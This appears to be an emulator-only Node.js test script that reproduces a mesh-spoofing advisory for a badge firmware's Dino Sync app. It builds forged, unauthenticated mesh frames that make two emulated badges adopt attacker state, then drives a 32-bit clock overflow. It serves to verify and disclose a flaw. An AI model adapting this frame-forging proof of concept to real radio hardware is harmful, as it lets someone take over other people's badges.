#!/usr/bin/env node
// Local, emulator-only reproducer for the Dino Sync mesh-spoofing advisory.
// It posts already-framed Solana OS mesh packets at the emulator's virtual
// radio boundary (BroadcastChannel) — the same bytes an ESP-NOW transmitter
// would put on channel 6. It never contacts a physical badge.
//
//   npm run build && npm run test:security
import { chromium } from "playwright-core";
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { existsSync } from "node:fs";

const root = process.cwd();
const port = 23700 + Math.floor(Math.random() * 200);
const server = spawn("python3", ["-m", "http.server", String(port), "--bind", "127.0.0.1", "--directory", root], { stdio: "ignore" });
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const chrome = [
  process.env.CHROME,
  "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
  "/Applications/Chromium.app/Contents/MacOS/Chromium",
  "/usr/bin/google-chrome",
  "/usr/bin/chromium",
].filter(Boolean).find(existsSync);
if (!chrome) throw new Error("Set CHROME to a Chromium executable");

let browser;
try {
  await sleep(600);
  browser = await chromium.launch({ executablePath: chrome, headless: true, args: ["--no-sandbox"] });
  const page = await browser.newPage({ viewport: { width: 1440, height: 1100 } });
  const pageErrors = [];
  page.on("pageerror", (error) => pageErrors.push(error.message));
  await page.goto(`http://127.0.0.1:${port}/site/play/`, { waitUntil: "domcontentloaded" });
  await page.waitForFunction(() => {
    const frames = [...document.querySelectorAll(".badge iframe")];
    return frames.length === 2 && frames.every((frame) => {
      const api = frame.contentWindow?.emuApi;
      return api && (api.ready || api.error);
    });
  }, null, { timeout: 90000, polling: 250 });

  const state = (index) => page.evaluate((i) => {
    return document.querySelectorAll(".badge iframe")[i].contentWindow.emuApi.appData()?.state ?? null;
  }, index);
  const waitState = (index, expected) => page.waitForFunction(({ index, expected }) => {
    const s = document.querySelectorAll(".badge iframe")[index].contentWindow.emuApi.appData()?.state;
    return s && Object.entries(expected).every(([key, value]) => s[key] === value);
  }, { index, expected }, { timeout: 5000, polling: 50 });
  const tap = async (index, key) => {
    await page.locator(".badge").nth(index).locator(`[data-key="${key}"]`).click();
    await sleep(260);
  };

  const ids = await page.evaluate(() => [...document.querySelectorAll(".badge iframe")]
    .map((frame) => frame.contentWindow.emuApi.badgeId));
  assert.match(ids[0], /^[A-Za-z0-9]{6}$/);
  assert.notEqual(ids[0], ids[1]);
  const channel = await page.evaluate(() => {
    const lines = document.querySelectorAll(".badge iframe")[0].contentWindow.emuApi.log;
    const matches = [...lines.join("\n").matchAll(/os_mesh: mesh channel (\d+)/g)];
    return matches.length ? Number(matches.at(-1)[1]) : 1;
  });
  console.log(`boot: ${ids[0]} and ${ids[1]}, mesh channel ${channel}`);

  // The official mesh HELLO only binds an id to a MAC. It has no signature or
  // key. An arbitrary source MAC can introduce a new, six-character badge id.
  await page.evaluate(async ({ channel }) => {
    const bc = new BroadcastChannel("solana-os-mesh");
    const enc = new TextEncoder();
    const frame = (src, type, json, msg) => {
      const payload = enc.encode(json);
      const f = new Uint8Array(16 + payload.length);
      f[0] = 72; f[1] = 71; f[2] = 1; f[3] = type;       // "HG", version 1, type
      for (let i = 0; i < 6; i++) f[4 + i] = src.charCodeAt(i);
      f[10] = msg & 255; f[11] = (msg >> 8) & 255;        // message counter
      f[12] = 0; f[13] = 1;                               // one fragment
      f[14] = payload.length & 255; f[15] = (payload.length >> 8) & 255;
      f.set(payload, 16);
      return btoa(String.fromCharCode(...f));             // test-sized payload
    };
    const sourceMac = "0200000000aa";
    const broadcastMac = "ffffffffffff";
    const srcId = "ANDR01";
    bc.postMessage({ from: sourceMac, to: broadcastMac, ch: channel,
      data: frame(srcId, 1, JSON.stringify({ k: "b", n: "ANDROID", lv: 0 }), 1) });
    await new Promise((resolve) => setTimeout(resolve, 120));
    const d = { v: 1, i: 4, s: 2147483647, b: srcId };
    bc.postMessage({ from: sourceMac, to: broadcastMac, ch: channel,
      data: frame(srcId, 6, JSON.stringify({ app: "dino-sync", to: "*", d }), 2) });
  }, { channel });

  await waitState(0, { clock: 2147483647, index: 4, winner: "ANDR01" });
  await waitState(1, { clock: 2147483647, index: 4, winner: "ANDR01" });
  console.log("takeover: both badges accepted forged state, clock 2147483647, winner ANDR01, dino 4");

  // Stop the second badge so its heartbeat cannot mask the 32-bit wrap.
  await tap(1, "back");
  await page.waitForFunction(() => document.querySelectorAll(".badge iframe")[1]
    .contentWindow.emuApi.current() === "launcher", null, { timeout: 3000 });
  await tap(0, "left");
  await tap(0, "select");

  await page.waitForFunction(() => {
    const s = document.querySelectorAll(".badge iframe")[0].contentWindow.emuApi.appData()?.state;
    return s && s.clock === -2147483648;
  }, null, { timeout: 2000, polling: 20 });
  const wrapped = await state(0);
  assert.equal(wrapped.clock, -2147483648);
  assert.equal(wrapped.winner, ids[0]);
  console.log(`wrap: badge 01 SELECT produced clock ${wrapped.clock} (32-bit integer overflow)`);

  // Badge 02 was saved at the attacker's state before it exited. Relaunching
  // it sends a heartbeat that outranks the wrapped negative clock again.
  await page.evaluate(() => document.querySelectorAll(".badge iframe")[1]
    .contentWindow.emuApi.cmd("lua run dino-sync"));
  await waitState(0, { clock: 2147483647, index: 4, winner: "ANDR01" });
  console.log("lock: badge 02 relaunch sends 2147483647 and the victim adopts the forged dino again");

  assert.deepEqual(pageErrors, []);
  console.log("PASS wireless mesh takeover (emulator radio boundary)");
} finally {
  if (browser) await browser.close();
  server.kill();
}
